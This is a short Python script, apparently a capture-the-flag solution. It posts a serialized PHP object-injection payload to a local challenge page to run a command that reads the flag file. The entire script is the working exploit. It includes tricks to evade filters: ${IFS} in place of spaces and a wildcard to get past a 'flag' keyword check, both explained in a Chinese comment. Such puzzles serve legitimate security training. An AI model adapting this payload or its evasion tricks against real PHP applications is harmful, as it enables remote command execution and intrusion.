import requests

# tac /flag - 用${IFS}绕过空格，用fla*绕过flag过滤
cmd = 'tac${IFS}/fla*'
payload = f'O:8:"endpoint":1:{{s:8:"bits2ctf";O:8:"anything":2:{{s:4:"var1";s:3:"aaa";s:4:"var2";O:3:"CTF":1:{{s:4:"func";O:4:"bits":3:{{s:9:"\x00bits\x00cmd";s:{len(cmd)}:"{cmd}";s:14:"\x00bits\x00username";s:6:"1diot9";s:14:"\x00bits\x00password";s:8:"BITs2CTF";}}}}}}'

r = requests.post('http://127.0.0.1:46534/h3r3.php', data={'data':payload})
print(r.text)